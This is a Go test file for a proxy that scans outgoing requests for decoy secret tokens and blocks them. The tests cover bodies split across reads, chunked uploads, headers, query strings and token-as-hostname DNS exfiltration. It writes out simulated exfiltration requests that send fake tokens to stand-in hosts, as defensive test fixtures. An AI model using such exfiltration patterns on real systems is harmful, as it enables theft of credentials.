package proxy

import (
	"bufio"
	"bytes"
	"errors"
	"io"
	"net"
	"net/http"
	"net/url"
	"strconv"
	"strings"
	"sync/atomic"
	"testing"
	"testing/iotest"
	"time"
)

// Canaries like the decoys': mixed case, / and +, and one much longer.
var (
	awsCanary  = "wJalrXUtnFEMI/K7MDENG+bPxRfiCYzEXAMPLEKY"
	npmCanary  = "npm_Ab3dEf6hIj9kLm2nOp5qRs8tUv1wXy4zA7bC"
	longCanary = "1//0" + strings.Repeat("Zq8x", 25)
	canaries   = []string{awsCanary, npmCanary, longCanary}
)

func testScanner(t *testing.T) *scanner {
	t.Helper()
	s, err := newScanner(canaries)
	if err != nil {
		t.Fatal(err)
	}
	return s
}

func TestMatcherFinds(t *testing.T) {
	s := testScanner(t)
	for _, tt := range []struct {
		text string
		want bool
	}{
		{awsCanary, true},
		{"key=" + awsCanary + "&x=1", true},
		{awsCanary[:len(awsCanary)-1], false}, // not whole
		{strings.ToLower(awsCanary), false},   // exact for bodies
		{"nothing to see " + strings.Repeat("a", 500), false},
		{"pre" + longCanary, true},
		{"", false},
	} {
		if got := s.exact.find([]byte(tt.text)); got != tt.want {
			t.Errorf("exact.find(%.40q) = %v", tt.text, got)
		}
	}
	if !s.folded.find([]byte(strings.ToLower(npmCanary) + ".example")) {
		t.Error("folded.find missed a lowercased canary")
	}
	if _, err := newScanner([]string{"short"}); err == nil {
		t.Error("a canary shorter than the index was accepted")
	}
}

// readScanned reads r (body behind chunks) through the scanner until it
// ends or refuses, returning what it passed on.
func readScanned(s *scanner, body io.Reader) ([]byte, error) {
	var out bytes.Buffer
	_, err := io.Copy(&out, s.body(io.NopCloser(body)))
	return out.Bytes(), err
}

// splitReader returns its data in pieces cut at the given offsets.
type splitReader struct {
	data []byte
	cuts []int
}

func (r *splitReader) Read(p []byte) (int, error) {
	if len(r.data) == 0 {
		return 0, io.EOF
	}
	n := len(r.data)
	if len(r.cuts) > 0 {
		n, r.cuts = r.cuts[0], r.cuts[1:]
	}
	n = min(n, len(p), len(r.data))
	copy(p, r.data[:n])
	r.data = r.data[n:]
	return n, nil
}

// The M23 review focus: a canary split across reads, at every possible
// point, is found, and not one byte of it is passed on first.
func TestBodyCanaryAcrossChunkBoundaries(t *testing.T) {
	s := testScanner(t)
	prefix := strings.Repeat("p", 300)
	for _, canary := range canaries {
		body := prefix + canary + strings.Repeat("s", 50)
		for cut := 1; cut < len(canary); cut++ {
			// One read ends inside the canary, the next finishes it.
			r := &splitReader{data: []byte(body), cuts: []int{len(prefix) + cut}}
			out, err := readScanned(s, r)
			if !errors.Is(err, errCanary) {
				t.Fatalf("%.10s… cut at %d: err %v, want errCanary", canary, cut, err)
			}
			if len(out) > len(prefix) {
				t.Fatalf("%.10s… cut at %d: passed on %q before refusing", canary, cut, out[len(prefix):])
			}
		}
		// A byte at a time.
		out, err := readScanned(s, iotest.OneByteReader(strings.NewReader(body)))
		if !errors.Is(err, errCanary) || len(out) > len(prefix) {
			t.Errorf("%.10s… byte by byte: err %v, passed on %d bytes", canary, err, len(out))
		}
	}
}

// A clean body passes through whole and unchanged, however it's cut,
// including its held-back tail (which ends like the start of a canary).
func TestCleanBodyPassesUnchanged(t *testing.T) {
	s := testScanner(t)
	var b strings.Builder
	for i := range 20000 {
		b.WriteByte("abcdefghij/+="[i%13])
	}
	body := b.String() + awsCanary[:30] // almost a canary, at the very end
	for _, r := range []io.Reader{
		strings.NewReader(body),
		iotest.OneByteReader(strings.NewReader(body)),
		iotest.HalfReader(strings.NewReader(body)),
		&splitReader{data: []byte(body), cuts: []int{7, 99, 1000, 3, 50000}},
	} {
		out, err := readScanned(s, r)
		if err != nil || string(out) != body {
			t.Fatalf("err %v, passed on %d of %d bytes (equal: %v)", err, len(out), len(body), string(out) == body)
		}
	}
}

func TestHeadScan(t *testing.T) {
	s := testScanner(t)
	req := func(raw string) *http.Request {
		r, err := http.ReadRequest(bufio.NewReader(strings.NewReader(raw)))
		if err != nil {
			t.Fatal(err)
		}
		return r
	}
	for _, tt := range []struct{ name, raw, host, want string }{
		{"clean", "GET http://a.test/x?y=1 HTTP/1.1\r\nHost: a.test\r\nAccept: */*\r\n\r\n", "a.test", ""},
		{"host, lowercased", "CONNECT " + strings.ToLower(npmCanary) + ".example:443 HTTP/1.1\r\n\r\n", strings.ToLower(npmCanary) + ".example", "hostname"},
		{"query", "GET http://a.test/c?k=" + npmCanary + " HTTP/1.1\r\n\r\n", "a.test", "request line"},
		{"query, percent-encoded", "GET http://a.test/c?k=" + url.QueryEscape(awsCanary) + " HTTP/1.1\r\n\r\n", "a.test", "request line"},
		{"header", "GET http://a.test/ HTTP/1.1\r\nAuthorization: Bearer " + npmCanary + "\r\n\r\n", "a.test", "headers"},
		// Go's parser drops the Host header of a full-URL request, and the
		// proxy sends the URL's host instead (M18): it never leaves.
		{"Host header, never sent", "GET http://a.test/ HTTP/1.1\r\nHost: " + npmCanary + "\r\n\r\n", "a.test", ""},
		{"proxy auth on CONNECT", "CONNECT a.test:443 HTTP/1.1\r\nProxy-Authorization: Basic " + awsCanary + "\r\n\r\n", "a.test", "headers"},
	} {
		if got := s.head(req(tt.raw), tt.host); got != tt.want {
			t.Errorf("%s: %q, want %q", tt.name, got, tt.want)
		}
	}
}

// ---- through the proxy -------------------------------------------------------------

func scanningProxy(t *testing.T) (*testProxy, *atomic.Int32) {
	t.Helper()
	tp := newTestProxy(t)
	alarms := &atomic.Int32{}
	if err := tp.Scan(canaries, func() { alarms.Add(1) }); err != nil {
		t.Fatal(err)
	}
	return tp, alarms
}

func canaryEvent(t *testing.T, tp *testProxy, where string) Event {
	t.Helper()
	for _, e := range tp.Events() {
		if e.Canary != "" {
			if e.Canary != where {
				t.Errorf("canary found in the %s, want the %s", e.Canary, where)
			}
			return e
		}
	}
	t.Fatalf("no canary event in %+v", tp.Events())
	return Event{}
}

// Benchmark A12: a package allowed a host posts a decoy token to it over
// plain HTTP. Refused, alarm raised, and the token never reaches the host.
func TestCanaryInBodyToAnAllowedHost(t *testing.T) {
	tp, alarms := scanningProxy(t)
	srv, ch := upstream(t)
	tp.route("allowed.test:80", srv.Listener.Addr().String())
	sock := tp.listen(t, "node_modules/x", "allowed.test")
	body := "token=" + npmCanary
	resp, _ := send(t, sock, "POST http://allowed.test/sink HTTP/1.1\r\nHost: allowed.test\r\nContent-Length: "+
		itoa(len(body))+"\r\n\r\n"+body)
	if resp.StatusCode != http.StatusForbidden || alarms.Load() == 0 {
		t.Fatalf("status %d, alarms %d", resp.StatusCode, alarms.Load())
	}
	if e := canaryEvent(t, tp, "body"); e.Socket != "node_modules/x" || e.Host != "allowed.test" || !e.Allowed {
		t.Errorf("event %+v", e)
	}
	select {
	case got := <-ch:
		if strings.Contains(got.body, npmCanary[:prefixLen]) {
			t.Errorf("upstream received %q", got.body)
		}
	case <-time.After(200 * time.Millisecond):
	}
}

// The same with the body sent in pieces, slowly, a TCP write each, cut
// inside the canary: chunked transfer encoding and the client's writes are
// both boundaries.
func TestCanarySplitAcrossWrites(t *testing.T) {
	tp, alarms := scanningProxy(t)
	srv, ch := upstream(t)
	tp.route("allowed.test:80", srv.Listener.Addr().String())
	sock := tp.listen(t, "x", "allowed.test")
	c, err := net.Dial("unix", sock)
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	c.SetDeadline(time.Now().Add(10 * time.Second))
	half := len(awsCanary) / 2
	pieces := []string{
		"POST http://allowed.test/sink HTTP/1.1\r\nHost: allowed.test\r\nTransfer-Encoding: chunked\r\n\r\n",
		chunk("lead-in " + awsCanary[:half]),
		chunk(awsCanary[half:] + " trailing"),
		"0\r\n\r\n",
	}
	for _, p := range pieces {
		io.WriteString(c, p)
		time.Sleep(20 * time.Millisecond)
	}
	resp, err := http.ReadResponse(bufio.NewReader(c), nil)
	if err != nil || resp.StatusCode != http.StatusForbidden || alarms.Load() == 0 {
		t.Fatalf("response %v, err %v, alarms %d", resp, err, alarms.Load())
	}
	canaryEvent(t, tp, "body")
	select {
	case got := <-ch:
		if strings.Contains(got.body, awsCanary[:half]) {
			t.Errorf("upstream received part of the canary: %q", got.body)
		}
	case <-time.After(200 * time.Millisecond):
	}
}

func chunk(s string) string { return strconv.FormatInt(int64(len(s)), 16) + "\r\n" + s + "\r\n" }

// DNS exfiltration: a token as a hostname. Refused before any dial, for a
// host nobody is allowed, whatever the case it was written in.
func TestCanaryInAHostname(t *testing.T) {
	tp, alarms := scanningProxy(t)
	sock := tp.listen(t, "x")
	resp, _ := send(t, sock, "CONNECT "+strings.ToLower(npmCanary)+".example:443 HTTP/1.1\r\n\r\n")
	if resp.StatusCode != http.StatusForbidden || alarms.Load() == 0 || tp.dials.Load() != 0 {
		t.Fatalf("status %d, alarms %d, dials %d", resp.StatusCode, alarms.Load(), tp.dials.Load())
	}
	if e := canaryEvent(t, tp, "hostname"); e.Allowed || e.Host == "" {
		t.Errorf("event %+v", e)
	}
}

// A canary in the head of a request to an allowed host: refused before the
// host is ever dialed.
func TestCanaryInTheHeadIsNeverDialed(t *testing.T) {
	tp, alarms := scanningProxy(t)
	srv, _ := upstream(t)
	tp.route("allowed.test:80", srv.Listener.Addr().String())
	sock := tp.listen(t, "x", "allowed.test")
	for _, raw := range []string{
		"GET http://allowed.test/c?k=" + url.QueryEscape(awsCanary) + " HTTP/1.1\r\nHost: allowed.test\r\n\r\n",
		"GET http://allowed.test/ HTTP/1.1\r\nHost: allowed.test\r\nX-Token: " + longCanary + "\r\n\r\n",
	} {
		if resp, _ := send(t, sock, raw); resp.StatusCode != http.StatusForbidden {
			t.Errorf("status %d", resp.StatusCode)
		}
	}
	if tp.dials.Load() != 0 || alarms.Load() != 2 {
		t.Errorf("dials %d, alarms %d", tp.dials.Load(), alarms.Load())
	}
}

// No canary, no change: a large upload arrives whole.
func TestCleanUploadArrivesWhole(t *testing.T) {
	tp, alarms := scanningProxy(t)
	srv, ch := upstream(t)
	tp.route("allowed.test:80", srv.Listener.Addr().String())
	sock := tp.listen(t, "x", "allowed.test")
	body := strings.Repeat("0123456789abcdef", 64<<10) // 1 MiB
	resp, _ := send(t, sock, "POST http://allowed.test/up HTTP/1.1\r\nHost: allowed.test\r\nContent-Length: "+
		itoa(len(body))+"\r\n\r\n"+body)
	if resp.StatusCode != 200 || alarms.Load() != 0 {
		t.Fatalf("status %d, alarms %d", resp.StatusCode, alarms.Load())
	}
	if got := <-ch; got.body != body {
		t.Errorf("upstream got %d bytes, want %d", len(got.body), len(body))
	}
}

func TestScanAfterListenIsRefused(t *testing.T) {
	tp := newTestProxy(t)
	tp.listen(t, "x")
	if err := tp.Scan(canaries, func() {}); err == nil {
		t.Error("Scan after Listen succeeded: earlier connections would go unscanned")
	}
}

func itoa(n int) string { return strconv.Itoa(n) }
